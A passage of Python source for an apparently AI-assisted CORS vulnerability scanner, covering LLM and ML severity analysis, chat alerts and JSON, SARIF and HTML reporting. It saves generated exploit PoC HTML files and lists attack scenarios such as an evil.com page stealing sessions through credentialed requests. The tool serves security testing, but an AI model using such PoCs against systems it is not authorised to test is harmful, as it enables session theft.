            "# settings.py (django-cors-headers)\n"
            "CORS_ALLOWED_ORIGINS = ['https://trusted.com']\n"
            "CORS_ALLOW_CREDENTIALS = True\n"
            "CORS_ALLOW_ALL_ORIGINS = False  # Never True in production"
        ),
    }

    @classmethod
    def interpret(cls, findings: list[CORSFinding], engine: str = "SmartInterpreter") -> AIAnalysisResult:
        vuln = [f for f in findings if f.is_vulnerable]
        if not vuln:
            return AIAnalysisResult(
                engine=engine, confidence=0.95, risk_score=0.0,
                interpretation="No CORS vulnerabilities detected. Configuration appears secure.",
                recommendations=["Monitor CORS headers after each deployment."],
                cve_references=[], attack_scenarios=[], remediation_code={},
            )
        max_sev   = max({"CRITICAL":10,"HIGH":7,"MEDIUM":4,"LOW":2,"INFO":0}.get(f.severity,0) for f in vuln)
        risk      = min(10.0, max_sev * len(vuln) / max(len(findings),1) * 2 + max_sev*0.5)
        creds     = any(f.acac.lower()=="true" for f in vuln)
        cves      = list({c for f in vuln for c in cls.CVE_MAP.get(f.vuln_type,[])})
        scenarios = []
        if creds:
            scenarios.append("Attacker hosts evil.com → lures authenticated victim → steals session via credentialed XHR.")
        if any(f.acao=="null" for f in vuln):
            scenarios.append("Sandboxed iframe (null origin) bypasses SOP → cross-origin data exfiltration.")
        if any("Prefix" in f.vuln_type for f in vuln):
            scenarios.append("Subdomain takeover + suffix bypass → attacker becomes trusted CORS origin.")
        if any(f.endpoint_type=="auth" for f in vuln):
            scenarios.append("Auth endpoint exposed → token theft → full account takeover.")
        return AIAnalysisResult(
            engine=engine, confidence=0.88, risk_score=round(risk,2),
            interpretation=(
                f"Detected {len(vuln)} CORS issue(s) across {len({f.url for f in vuln})} endpoint(s). "
                f"{'Credentials exposed – session hijack risk is CRITICAL.' if creds else 'No credential leakage, but cross-origin data exposure confirmed.'}"
            ),
            recommendations=[
                "Implement strict server-side Origin allowlist – never reflect the request Origin blindly.",
                "Never set Access-Control-Allow-Credentials: true with a wildcard or reflected ACAO.",
                "Reject 'null' Origin in production – it's exploitable via sandboxed iframes.",
                "Add Vary: Origin to prevent CORS-poisoned CDN cache responses.",
                "Automate CORS regression tests in CI/CD pipeline after every deployment.",
                "Audit all CORS-enabled endpoints including WebSocket upgrade endpoints.",
            ],
            cve_references=cves,
            attack_scenarios=scenarios,
            remediation_code=cls.REMEDIATION_CODE,
        )


# ─────────────────────────────────────────────────────────────────────────────
#  7 ▸ LOCAL LLM  →  OFFLINE ANALYSIS
# ─────────────────────────────────────────────────────────────────────────────
class LocalLLMAnalyzer:
    OLLAMA_URL = "http://localhost:11434/api/generate"

    def __init__(self, model="mistral"):
        self.model     = model
        self.available = self._probe()

    def _probe(self):
        try:
            return requests.get("http://localhost:11434/api/tags",timeout=2).status_code==200
        except Exception:
            return False

    def analyze(self, findings: list[CORSFinding]) -> AIAnalysisResult:
        if not self.available:
            return OfflineAnalyzer.analyze(findings)
        vuln = [f for f in findings if f.is_vulnerable]
        prompt = (
            "Security expert. Analyse these CORS findings. "
            "Reply ONLY JSON: {risk_score,confidence,interpretation,recommendations,attack_scenarios}\n"
            + json.dumps([{"url":f.url,"type":f.vuln_type,"sev":f.severity} for f in vuln[:5]])
        )
        try:
            r = requests.post(self.OLLAMA_URL, json={"model":self.model,"prompt":prompt,"stream":False},timeout=60)
            text = r.json().get("response","")
            m = re.search(r"\{.*\}", text, re.DOTALL)
            data = json.loads(m.group()) if m else {}
            return AIAnalysisResult(
                engine=f"LocalLLM ({self.model})",
                confidence=data.get("confidence",0.75),
                risk_score=data.get("risk_score",5.0),
                interpretation=data.get("interpretation","Local LLM analysis."),
                recommendations=data.get("recommendations",[]),
                cve_references=[],
                attack_scenarios=data.get("attack_scenarios",[]),
                remediation_code={},
            )
        except Exception:
            return OfflineAnalyzer.analyze(findings)


class OfflineAnalyzer:
    @staticmethod
    def analyze(findings: list[CORSFinding]) -> AIAnalysisResult:
        vuln = [f for f in findings if f.is_vulnerable]
        crit = sum(1 for f in vuln if f.severity=="CRITICAL")
        high = sum(1 for f in vuln if f.severity=="HIGH")
        risk = min(10.0, crit*3.5 + high*2.0 + len(vuln)*0.3)
        return AIAnalysisResult(
            engine="OfflineAnalyzer", confidence=0.80, risk_score=round(risk,2),
            interpretation=(
                f"Offline analysis: {len(vuln)} CORS issue(s) – {crit} CRITICAL, {high} HIGH. "
                f"{'IMMEDIATE action required.' if crit>0 else 'Review recommended.'}"
            ),
            recommendations=[
                "Restrict CORS to known trusted origins.",
                "Remove wildcard ACAO in any authenticated context.",
                "Implement CSRF tokens as defence-in-depth.",
            ],
            cve_references=[], attack_scenarios=[], remediation_code={},
        )


# ─────────────────────────────────────────────────────────────────────────────
#  8 ▸ ML CLASSIFIER  →  PATTERN RECOGNITION
# ─────────────────────────────────────────────────────────────────────────────
class MLClassifier:
    def __init__(self):
        self.model   = None
        self.encoder = None
        self.trained = False
        if HAS_SKLEARN:
            self._train()

    def _features(self, f: CORSFinding):
        return [
            int(f.acao=="*"),
            int(f.acao not in ("","*","null") and f.acao==f.origin_tested),
            int(f.acao=="null"),
            int(f.acac.lower()=="true"),
            int(f.method=="OPTIONS"),
            int("origin" not in f.vary_header.lower()),
            int(200<=f.status_code<300),
            int(bool(f.acam)),
            int(bool(f.acah)),
            int(f.endpoint_type in ("auth","admin","payment")),
            int(f.is_authenticated),
            int("Preflight" in f.vuln_type),
            int("JSONP" in f.vuln_type),
        ]

    def _train(self):
        rng = random.Random(42)
        templates = [
            ([1,0,0,0,0,1,1,0,0,0,0,0,0], "MEDIUM"),
            ([1,0,0,1,0,1,1,0,0,0,0,0,0], "CRITICAL"),
            ([0,1,0,0,0,1,1,1,1,0,0,0,0], "HIGH"),
            ([0,1,0,1,0,1,1,1,1,0,0,0,0], "CRITICAL"),
            ([0,0,1,0,0,1,1,0,0,0,0,0,0], "HIGH"),
            ([0,0,1,1,0,1,1,0,0,0,0,0,0], "CRITICAL"),
            ([0,0,0,0,1,0,1,1,1,0,0,0,0], "INFO"),
            ([0,1,0,1,0,1,1,1,0,1,1,0,0], "CRITICAL"),
            ([0,0,0,0,0,1,1,0,0,0,0,1,0], "HIGH"),
            ([0,0,0,0,0,1,1,0,0,0,0,0,1], "HIGH"),
            ([0,1,0,0,0,1,1,0,0,1,0,0,0], "HIGH"),
        ]
        X, y = [], []
        for feat, label in templates:
            for _ in range(100):
                noisy = [max(0,min(1,v+rng.choice([-1,0,0,0,1])*rng.randint(0,1))) for v in feat]
                X.append(noisy); y.append(label)
        self.encoder = LabelEncoder().fit(y)
        self.model   = GradientBoostingClassifier(n_estimators=150,random_state=42)
        self.model.fit(np.array(X), self.encoder.transform(y))
        self.trained = True

    def classify_all(self, findings: list[CORSFinding]) -> dict:
        if not self.trained:
            return {}
        results = {}
        for f in findings:
            feat = np.array([self._features(f)])
            pred = self.encoder.inverse_transform(self.model.predict(feat))[0]
            prob = round(max(self.model.predict_proba(feat)[0]),3)
            key  = f"{f.url}|{f.method}|{f.origin_tested[:30]}"
            results[key] = {"ml_severity": pred, "ml_confidence": prob}
        return results


class PatternRecognizer:
    @staticmethod
    def recognize(findings: list[CORSFinding], ml_preds: dict) -> dict:
        vuln = [f for f in findings if f.is_vulnerable]
        by_type   = defaultdict(int)
        by_sev    = defaultdict(int)
        by_method = defaultdict(int)
        by_ep     = defaultdict(int)
        for f in vuln:
            by_type[f.vuln_type]   += 1
            by_sev[f.severity]     += 1
            by_method[f.method]    += 1
            by_ep[f.endpoint_type] += 1
        # ML consensus
        ml_sev_counts = defaultdict(int)
        for v in ml_preds.values():
            ml_sev_counts[v.get("ml_severity","?")] += 1
        return {
            "vuln_type_dist":     dict(by_type),
            "severity_dist":      dict(by_sev),
            "method_dist":        dict(by_method),
            "endpoint_type_dist": dict(by_ep),
            "ml_severity_dist":   dict(ml_sev_counts),
            "most_common_vuln":   max(by_type,key=by_type.get) if by_type else "None",
            "most_exposed_type":  max(by_ep,key=by_ep.get) if by_ep else "None",
            "total_vulnerable":   len(vuln),
            "unique_vuln_urls":   len({f.url for f in vuln}),
            "credentials_exposed":any(f.acac.lower()=="true" for f in vuln),
        }


# ─────────────────────────────────────────────────────────────────────────────
#  9 ▸ AI ENGINE  (consensus orchestrator)
# ─────────────────────────────────────────────────────────────────────────────
class AIEngine:
    def __init__(self, openai_key="", local_model="mistral", verbose=False):
        self.gpt4      = GPT4Analyzer(api_key=openai_key)
        self.local     = LocalLLMAnalyzer(model=local_model)
        self.ml        = MLClassifier()
        self.verbose   = verbose

    def process(self, findings):
        if self.verbose:
            cp("\n[AI Engine] Running all analysis pipelines…", C.BLUE, bold=True)

        gpt4_result  = self.gpt4.analyze(findings)
        local_result = self.local.analyze(findings)
        ml_preds     = self.ml.classify_all(findings)
        patterns     = PatternRecognizer.recognize(findings, ml_preds)

        # Consensus: average risk scores, flag disagreement
        scores = [gpt4_result.risk_score, local_result.risk_score]
        consensus = {
            "avg_risk_score": round(sum(scores)/len(scores), 2),
            "max_risk_score": max(scores),
            "engines_agree":  abs(scores[0]-scores[1]) < 2.0,
            "disagreement_note": (
                "Engines disagree significantly – manual review recommended."
                if abs(scores[0]-scores[1]) >= 2.0 else "Engines in agreement."
            ),
        }
        return [gpt4_result, local_result], ml_preds, patterns, consensus


# ─────────────────────────────────────────────────────────────────────────────
#  10 ▸ ALERT INTEGRATIONS
# ─────────────────────────────────────────────────────────────────────────────
class AlertManager:
    def __init__(self, slack_url="", discord_url="", teams_url=""):
        self.slack   = slack_url
        self.discord = discord_url
        self.teams   = teams_url

    def notify(self, report: "IntelligentReport"):
        if self.slack:   self._slack(report)
        if self.discord: self._discord(report)
        if self.teams:   self._teams(report)

    def _slack(self, report):
        sev_emoji = {"CRITICAL":"🔴","HIGH":"🟠","MEDIUM":"🟡","LOW":"🔵","SAFE":"🟢"}
        vuln_count = len([f for f in report.findings if f.is_vulnerable])
        payload = {
            "text": f"{sev_emoji.get(report.overall_risk,'⚪')} *CORS Scan Complete* – {report.overall_risk}",
            "attachments": [{
                "color": "danger" if report.overall_risk in ("CRITICAL","HIGH") else "warning",
                "fields": [
                    {"title":"Target","value":report.target,"short":True},
                    {"title":"Risk","value":report.overall_risk,"short":True},
                    {"title":"Vulnerabilities","value":str(vuln_count),"short":True},
                    {"title":"Chains Detected","value":str(len(report.attack_chains)),"short":True},
                    {"title":"Summary","value":report.executive_summary[:300]},
                ],
            }],
        }
        try:
            requests.post(self.slack, json=payload, timeout=5)
            cp("[✓] Slack alert sent", C.GREEN)
        except Exception as e:
            cp(f"[!] Slack failed: {e}", C.YELLOW)

    def _discord(self, report):
        vuln_count = len([f for f in report.findings if f.is_vulnerable])
        payload = {"content": (
            f"🛡️ **CORS Scan – {report.overall_risk}**\n"
            f"Target: `{report.target}`\n"
            f"Vulnerabilities: **{vuln_count}** | Chains: **{len(report.attack_chains)}**\n"
            f"```{report.executive_summary[:300]}```"
        )}
        try:
            requests.post(self.discord, json=payload, timeout=5)
            cp("[✓] Discord alert sent", C.GREEN)
        except Exception as e:
            cp(f"[!] Discord failed: {e}", C.YELLOW)

    def _teams(self, report):
        payload = {
            "@type": "MessageCard",
            "summary": f"CORS Scan – {report.overall_risk}",
            "themeColor": "FF0000" if report.overall_risk in ("CRITICAL","HIGH") else "FFA500",
            "title": f"🛡️ CORS Scan Result – {report.overall_risk}",
            "text": report.executive_summary,
        }
        try:
            requests.post(self.teams, json=payload, timeout=5)
            cp("[✓] Teams alert sent", C.GREEN)
        except Exception as e:
            cp(f"[!] Teams failed: {e}", C.YELLOW)


# ─────────────────────────────────────────────────────────────────────────────
#  11 ▸ INTELLIGENT REPORT GENERATOR
# ─────────────────────────────────────────────────────────────────────────────
class ReportGenerator:
    SEV_ORDER = {"CRITICAL":0,"HIGH":1,"MEDIUM":2,"LOW":3,"INFO":4}
    SEV_COLOR = {
        "CRITICAL":"#dc2626","HIGH":"#ea580c","MEDIUM":"#d97706",
        "LOW":"#2563eb","INFO":"#6b7280","SAFE":"#16a34a","NEGLIGIBLE":"#16a34a",
    }

    def build(self, target, findings, ai_analyses, consensus, pocs, chains,
              patterns, biz_impact, scan_id, duration) -> IntelligentReport:
        vuln = [f for f in findings if f.is_vulnerable]
        risk = self._overall_risk(vuln, ai_analyses)
        recs = self._merge_recs(ai_analyses)
        summary = (
            f"Target: {target} | Risk: {risk} | Vulns: {len(vuln)} | "
            f"Chains: {len(chains)} | Business Impact: {biz_impact.get('level','?')} | "
            f"AI Consensus Risk: {consensus.get('avg_risk_score','?')}/10 – "
            + (ai_analyses[0].interpretation[:200] if ai_analyses else "N/A")
        )
        return IntelligentReport(
            scan_id=scan_id, timestamp=datetime.now().isoformat()+"Z",
            target=target, total_urls=len({f.url for f in findings}),
            findings=sorted(findings, key=lambda f:self.SEV_ORDER.get(f.severity,5)),
            ai_analyses=ai_analyses, consensus=consensus,
            exploit_pocs=pocs, attack_chains=chains,
            pattern_summary=patterns, overall_risk=risk,
            executive_summary=summary, remediation_plan=recs,
            business_impact=biz_impact, scan_duration_s=round(duration,2),
        )

    @staticmethod
    def _overall_risk(vuln, analyses):
        avg = (sum(a.risk_score for a in analyses)/len(analyses)) if analyses else 0
        if any(f.severity=="CRITICAL" for f in vuln) or avg>=8: return "CRITICAL"
        if any(f.severity=="HIGH"     for f in vuln) or avg>=6: return "HIGH"
        if any(f.severity=="MEDIUM"   for f in vuln) or avg>=3: return "MEDIUM"
        if vuln: return "LOW"
        return "SAFE"

    @staticmethod
    def _merge_recs(analyses):
        seen, out = set(), []
        for a in analyses:
            for r in a.recommendations:
                if r not in seen:
                    seen.add(r); out.append(r)
        return out

    # ── Console output ────────────────────────────────────────
    def print_console(self, r: IntelligentReport):
        risk_col = {
            "CRITICAL":C.RED,"HIGH":C.RED,"MEDIUM":C.YELLOW,
            "LOW":C.BLUE,"SAFE":C.GREEN,
        }.get(r.overall_risk, C.RESET)

        cp("\n" + "═"*72, C.CYAN, bold=True)
        cp("  AI-INTEGRATED CORS SCANNER  –  INTELLIGENT REPORT", C.CYAN, bold=True)
        cp("═"*72, C.CYAN, bold=True)
        cp(f"  Scan ID   : {r.scan_id}")
        cp(f"  Timestamp : {r.timestamp}")
        cp(f"  Target    : {r.target}")
        cp(f"  URLs      : {r.total_urls}  |  Duration: {r.scan_duration_s}s")
        cp(f"  Overall Risk: {r.overall_risk}", risk_col, bold=True)
        cp(f"  Business Impact: {r.business_impact.get('level','?')} "
           f"(score {r.business_impact.get('score','?')}/10)")
        print()

        cp("── Executive Summary ──────────────────────────────────────────", C.BOLD)
        cp(r.executive_summary); print()

        # Findings
        vuln = [f for f in r.findings if f.is_vulnerable]
        if vuln:
            cp(f"── Vulnerable Findings ({len(vuln)}) ──────────────────────────────────", C.RED, bold=True)
            for f in vuln:
                col = C.RED if f.severity in ("CRITICAL","HIGH") else C.YELLOW
                cp(f"  [{f.severity}] [{f.endpoint_type.upper()}] {f.method} {f.url}", col)
                cp(f"    Origin: {f.origin_tested[:50]}", C.DIM)
                cp(f"    ACAO:   {f.acao}  |  ACAC: {f.acac or '–'}", C.DIM)
                cp(f"    Type:   {f.vuln_type}", C.YELLOW)
                if f.is_authenticated:
                    cp("    ⚠️  Found while AUTHENTICATED (higher impact)", C.RED)
                print()
        else:
            cp("  ✅  No vulnerable endpoints found.\n", C.GREEN)

        # Attack Chains
        if r.attack_chains:
            cp(f"── Attack Chains Detected ({len(r.attack_chains)}) ──────────────────────────────", C.MAGENTA, bold=True)
            for ch in r.attack_chains:
                cp(f"  [{ch.severity}] {ch.chain_type}  (ID: {ch.chain_id})", C.RED)
                cp(f"  {ch.description}", C.DIM)
                cp("  Kill Chain:", C.YELLOW)
                for step in ch.kill_chain:
                    cp(f"    {step}", C.DIM)
                print()

        # PoCs
        if r.exploit_pocs:
            cp(f"── Exploit PoCs Generated ({len(r.exploit_pocs)}) ──────────────────────────────", C.RED, bold=True)
            for poc in r.exploit_pocs:
                cp(f"  [{poc.vuln_type}] → {poc.url}", C.YELLOW)
                cp(f"  Impact: {poc.impact}", C.DIM)
                print()

        # AI Analyses
        cp("── AI Engine Consensus ─────────────────────────────────────────", C.BLUE, bold=True)
        cp(f"  Avg Risk: {r.consensus.get('avg_risk_score')}/10  "
           f"Max: {r.consensus.get('max_risk_score')}/10  "
           f"{'✅ Agreed' if r.consensus.get('engines_agree') else '⚠️ Disagreement'}")
        cp(f"  {r.consensus.get('disagreement_note','')}", C.DIM)
        print()
        for a in r.ai_analyses:
            cp(f"  [{a.engine}]  Risk {a.risk_score}/10  Confidence {a.confidence:.0%}", C.CYAN)
            cp(f"  {a.interpretation}")
            for s in a.attack_scenarios:
                cp(f"    • {s}", C.DIM)
            if a.cve_references:
                cp(f"  CVEs: {', '.join(a.cve_references)}", C.DIM)
            print()

        # Pattern summary
        cp("── Pattern Recognition ─────────────────────────────────────────", C.BLUE, bold=True)
        ps = r.pattern_summary
        cp(f"  Type Distribution   : {ps.get('vuln_type_dist',{})}")
        cp(f"  Severity Distribution: {ps.get('severity_dist',{})}")
        cp(f"  Endpoint Types Hit  : {ps.get('endpoint_type_dist',{})}")
        cp(f"  Most Common Vuln    : {ps.get('most_common_vuln','N/A')}")
        cp(f"  Most Exposed Layer  : {ps.get('most_exposed_type','N/A')}")
        print()

        # Remediation
        cp("── Remediation Plan ────────────────────────────────────────────", C.GREEN, bold=True)
        for i,rec in enumerate(r.remediation_plan,1):
            cp(f"  {i:2}. {rec}", C.GREEN)

        # Remediation code snippets
        if r.ai_analyses and r.ai_analyses[0].remediation_code:
            cp("\n── Remediation Code Snippets ───────────────────────────────────", C.GREEN, bold=True)
            for platform, code in r.ai_analyses[0].remediation_code.items():
                cp(f"\n  [{platform.upper()}]", C.CYAN)
                for line in code.split("\n"):
                    cp(f"    {line}", C.DIM)

        cp("\n" + "═"*72, C.CYAN, bold=True)
        print()

    # ── JSON output ───────────────────────────────────────────
    def save_json(self, r: IntelligentReport, path: str):
        with open(path,"w",encoding="utf-8") as f:
            json.dump(asdict(r), f, indent=2, default=str)
        cp(f"[✓] JSON  → {path}", C.GREEN)

    # ── SARIF output (GitHub/GitLab native) ──────────────────
    def save_sarif(self, r: IntelligentReport, path: str):
        rules, results = [], []
        seen_rules = {}
        for f in r.findings:
            if not f.is_vulnerable:
                continue
            if f.vuln_type not in seen_rules:
                rule_id = re.sub(r"\W+","-",f.vuln_type).strip("-")
                seen_rules[f.vuln_type] = rule_id
                rules.append({
                    "id": rule_id,
                    "name": f.vuln_type,
                    "shortDescription": {"text": f.vuln_type},
                    "help": {"text": f"CORS vulnerability: {f.vuln_type}"},
                    "defaultConfiguration": {
                        "level": {"CRITICAL":"error","HIGH":"error",
                                  "MEDIUM":"warning","LOW":"note"}.get(f.severity,"note")
                    },
                })
            results.append({
                "ruleId": seen_rules[f.vuln_type],
                "level": {"CRITICAL":"error","HIGH":"error",
                          "MEDIUM":"warning","LOW":"note"}.get(f.severity,"note"),
                "message": {"text": f"{f.vuln_type} on {f.url} (Origin: {f.origin_tested})"},
                "locations": [{"physicalLocation":{"artifactLocation":{"uri":f.url}}}],
            })
        sarif = {
            "version":"2.1.0",
            "$schema":"https://json.schemastore.org/sarif-2.1.0.json",
            "runs":[{"tool":{"driver":{"name":"AI-CORS-Scanner","version":"4.0","rules":rules}},"results":results}],
        }
        with open(path,"w",encoding="utf-8") as fh:
            json.dump(sarif,fh,indent=2)
        cp(f"[✓] SARIF → {path}", C.GREEN)

    # ── PoC HTML files ────────────────────────────────────────
    def save_pocs(self, pocs: list[ExploitPoC], out_dir: str):
        Path(out_dir).mkdir(exist_ok=True)
        for i, poc in enumerate(pocs,1):
            name = re.sub(r"\W+","-",poc.vuln_type).strip("-").lower()
            p = Path(out_dir)/f"poc_{i:02d}_{name}.html"
            p.write_text(poc.html_payload, encoding="utf-8")
        cp(f"[✓] PoCs  → {out_dir}/ ({len(pocs)} files)", C.GREEN)

    # ── Interactive HTML dashboard ────────────────────────────
    def save_html(self, r: IntelligentReport, path: str):
        sc = self.SEV_COLOR
        vuln = [f for f in r.findings if f.is_vulnerable]

        # Chart data
        sev_labels = json.dumps(list(r.pattern_summary.get("severity_dist",{}).keys()))
        sev_data   = json.dumps(list(r.pattern_summary.get("severity_dist",{}).values()))
        type_labels= json.dumps(list(r.pattern_summary.get("vuln_type_dist",{}).keys()))
        type_data  = json.dumps(list(r.pattern_summary.get("vuln_type_dist",{}).values()))
        ep_labels  = json.dumps(list(r.pattern_summary.get("endpoint_type_dist",{}).keys()))
        ep_data    = json.dumps(list(r.pattern_summary.get("endpoint_type_dist",{}).values()))

        finding_rows = "".join(f"""
        <tr>
          <td><span class="badge" style="background:{sc.get(f.severity,'#6b7280')}">{f.severity}</span></td>
          <td><span class="badge" style="background:#334155">{f.endpoint_type}</span></td>
          <td><code>{f.method}</code></td>
          <td class="url-cell" title="{f.url}">{f.url[:80]}…</td>
          <td>{f.vuln_type}</td>
          <td><code>{f.acao or "–"}</code></td>
          <td>{'✅' if f.acac.lower()=='true' else '–'}</td>
          <td>{'🔐' if f.is_authenticated else '–'}</td>
        </tr>""" for f in vuln)

        chain_cards = "".join(f"""
        <div class="card chain-card">
          <div class="chain-header">
            <span class="badge" style="background:{sc.get(ch.severity,'#6b7280')}">{ch.severity}</span>
            <strong>{ch.chain_type}</strong>
            <code style="float:right">ID: {ch.chain_id}</code>
          </div>
          <p>{ch.description}</p>
          <ol>{"".join(f"<li>{s}</li>" for s in ch.kill_chain)}</ol>
        </div>""" for ch in r.attack_chains)

        ai_cards = "".join(f"""
        <div class="card">
          <h3>{a.engine}
            <span style="float:right;font-size:.85rem;font-weight:400">
              Risk: <strong>{a.risk_score}/10</strong> &nbsp;·&nbsp; {a.confidence:.0%} confidence
            </span>
          </h3>
          <p>{a.interpretation}</p>
          {"<h4>Attack Scenarios</h4><ul>"+"".join(f"<li>{s}</li>" for s in a.attack_scenarios)+"</ul>" if a.attack_scenarios else ""}
          {"<p><strong>CVEs:</strong> "+", ".join(a.cve_references)+"</p>" if a.cve_references else ""}
          {"<h4>Remediation Code</h4>"+"".join(f"<details><summary>{k.upper()}</summary><pre><code>{v}</code></pre></details>" for k,v in a.remediation_code.items()) if a.remediation_code else ""}
        </div>""" for a in r.ai_analyses)

        poc_cards = "".join(f"""
        <div class="card poc-card">
          <h4>PoC #{i}: {poc.vuln_type}</h4>
          <p><strong>Target:</strong> <code>{poc.url}</code></p>
          <p><strong>Impact:</strong> {poc.impact}</p>
          <details><summary>View HTML Payload</summary>
            <pre><code>{poc.html_payload.replace("<","&lt;").replace(">","&gt;")}</code></pre>
          </details>
        </div>""" for i,poc in enumerate(r.exploit_pocs,1))

        rem_html = "".join(f"<li>{rec}</li>" for rec in r.remediation_plan)
        risk_col = sc.get(r.overall_risk,"#6b7280")
        biz_col  = sc.get(r.business_impact.get("level",""),"#6b7280")

        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>CORS Scan Report – {r.scan_id}</title>
<script src="https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.min.js"></script>
<style>
  *{{box-sizing:border-box;margin:0;padding:0}}
  :root{{--bg:#0f172a;--card:#1e293b;--border:#334155;--text:#e2e8f0;--muted:#94a3b8;--accent:#38bdf8}}
  body{{font-family:'Segoe UI',system-ui,sans-serif;background:var(--bg);color:var(--text);line-height:1.6;font-size:14px}}
  header{{background:linear-gradient(135deg,#1e293b 0%,#0f172a 100%);padding:2rem;border-bottom:2px solid var(--border)}}
  header h1{{font-size:1.8rem;color:var(--accent);display:flex;align-items:center;gap:.5rem}}
  header p{{color:var(--muted);margin-top:.3rem;font-size:.9rem}}
  nav{{display:flex;gap:1rem;padding:1rem 2rem;background:#1e293b;border-bottom:1px solid var(--border);overflow-x:auto}}
  nav a{{color:var(--accent);text-decoration:none;font-size:.85rem;white-space:nowrap;padding:.3rem .7rem;border-radius:.5rem}}
  nav a:hover{{background:var(--border)}}
  main{{max-width:1400px;margin:0 auto;padding:2rem 1rem}}
  section{{margin-bottom:3rem;scroll-margin-top:4rem}}
  h2{{font-size:1.15rem;color:var(--accent);border-bottom:1px solid var(--border);padding-bottom:.5rem;margin-bottom:1.2rem}}
  h3{{font-size:1rem;color:var(--text);margin-bottom:.8rem}}
  h4{{font-size:.9rem;color:var(--muted);margin:.5rem 0}}
  .card{{background:var(--card);border:1px solid var(--border);border-radius:.75rem;padding:1.5rem;margin-bottom:1rem}}
  .chain-card{{border-left:3px solid #dc2626}}
  .poc-card{{border-left:3px solid #ea580c}}
  .chain-header{{display:flex;align-items:center;gap:.8rem;margin-bottom:.8rem}}
  .grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:1rem}}
  .stat{{background:var(--card);border:1px solid var(--border);border-radius:.75rem;padding:1.2rem;text-align:center}}
  .stat .num{{font-size:2rem;font-weight:700;color:var(--accent)}}
  .stat .lbl{{font-size:.75rem;color:var(--muted);margin-top:.2rem}}
  .badge{{color:#fff;padding:.2rem .6rem;border-radius:999px;font-size:.72rem;font-weight:700;white-space:nowrap}}
  table{{width:100%;border-collapse:collapse;font-size:.82rem}}
  th{{background:var(--card);color:var(--muted);text-align:left;padding:.7rem .5rem;position:sticky;top:0}}
  td{{padding:.6rem .5rem;border-bottom:1px solid var(--border);vertical-align:middle}}
  tr:hover td{{background:#ffffff08}}
  .url-cell{{max-width:250px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}}
  code{{background:var(--border);padding:.15rem .4rem;border-radius:.3rem;font-size:.8rem;font-family:monospace}}
  pre{{background:#0d1117;border:1px solid var(--border);border-radius:.5rem;padding:1rem;overflow-x:auto;font-size:.78rem;line-height:1.5}}
  details summary{{cursor:pointer;color:var(--accent);margin:.5rem 0;font-size:.85rem}}
  ol,ul{{padding-left:1.4rem}}
  li{{margin-bottom:.3rem;color:var(--muted)}}
  .charts{{display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:1.5rem;margin-bottom:2rem}}
  .chart-wrap{{background:var(--card);border:1px solid var(--border);border-radius:.75rem;padding:1rem}}
  .chart-wrap canvas{{max-height:220px}}
  .risk-banner{{display:inline-flex;align-items:center;gap:.5rem;padding:.5rem 1.5rem;border-radius:999px;font-weight:700;font-size:1.1rem;color:#fff;background:{risk_col}}}
  .consensus-box{{background:var(--card);border:1px solid var(--border);border-radius:.75rem;padding:1.2rem;display:flex;gap:2rem;flex-wrap:wrap}}
  .consensus-item{{text-align:center}}
  .consensus-item .val{{font-size:1.5rem;font-weight:700;color:var(--accent)}}
  .consensus-item .key{{font-size:.75rem;color:var(--muted)}}
  footer{{text-align:center;padding:1.5rem;color:#475569;font-size:.8rem;border-top:1px solid var(--border)}}
  .filter-bar{{display:flex;gap:.5rem;flex-wrap:wrap;margin-bottom:1rem}}
  .filter-btn{{background:var(--border);border:none;color:var(--text);padding:.3rem .8rem;border-radius:999px;cursor:pointer;font-size:.78rem}}
  .filter-btn.active{{background:var(--accent);color:#000}}
</style>
</head>
<body>
<header>
  <h1>🛡️ AI-Integrated CORS Scanner – Intelligent Report</h1>
  <p>Scan ID: <code>{r.scan_id}</code> &nbsp;·&nbsp; {r.timestamp} &nbsp;·&nbsp; Duration: {r.scan_duration_s}s</p>
  <p style="margin-top:.6rem">Target: <code>{r.target}</code></p>
  <p style="margin-top:.8rem">
    <span class="risk-banner">⚡ {r.overall_risk}</span>
    &nbsp;&nbsp;
    <span class="badge" style="background:{biz_col};font-size:.85rem;padding:.4rem 1rem">
      Business Impact: {r.business_impact.get('level','?')} ({r.business_impact.get('score','?')}/10)
    </span>
  </p>
</header>

<nav>
  <a href="#summary">Summary</a>
  <a href="#findings">Findings</a>
  <a href="#chains">Attack Chains</a>
  <a href="#pocs">Exploit PoCs</a>
  <a href="#ai">AI Analysis</a>
  <a href="#patterns">Patterns</a>
  <a href="#remediation">Remediation</a>
</nav>

<main>
  <!-- SUMMARY -->
  <section id="summary">
    <h2>📊 Scan Summary</h2>
    <div class="grid" style="margin-bottom:1.5rem">
      <div class="stat"><div class="num">{r.total_urls}</div><div class="lbl">URLs Scanned</div></div>
      <div class="stat"><div class="num">{len(vuln)}</div><div class="lbl">Vulnerable Findings</div></div>
      <div class="stat"><div class="num" style="color:#dc2626">{len([f for f in r.findings if f.severity=='CRITICAL'])}</div><div class="lbl">Critical</div></div>
      <div class="stat"><div class="num" style="color:#ea580c">{len([f for f in r.findings if f.severity=='HIGH'])}</div><div class="lbl">High</div></div>
      <div class="stat"><div class="num" style="color:#7c3aed">{len(r.attack_chains)}</div><div class="lbl">Attack Chains</div></div>
      <div class="stat"><div class="num" style="color:#ea580c">{len(r.exploit_pocs)}</div><div class="lbl">PoCs Generated</div></div>
      <div class="stat"><div class="num">{len(r.ai_analyses)}</div><div class="lbl">AI Engines</div></div>
      <div class="stat"><div class="num">{r.consensus.get('avg_risk_score','?')}</div><div class="lbl">AI Risk Score /10</div></div>
    </div>
    <div class="card"><p style="color:var(--muted)">{r.executive_summary}</p></div>
    <div class="consensus-box">
      <div class="consensus-item"><div class="val">{r.consensus.get('avg_risk_score')}/10</div><div class="key">Avg Risk</div></div>
      <div class="consensus-item"><div class="val">{r.consensus.get('max_risk_score')}/10</div><div class="key">Max Risk</div></div>
      <div class="consensus-item"><div class="val">{'✅' if r.consensus.get('engines_agree') else '⚠️'}</div><div class="key">Engines {'Agree' if r.consensus.get('engines_agree') else 'Disagree'}</div></div>
      <div class="consensus-item" style="flex:1"><div class="val" style="font-size:.9rem">{r.consensus.get('disagreement_note','')}</div><div class="key">Consensus Note</div></div>
    </div>
  </section>

  <!-- CHARTS -->
  <div class="charts">
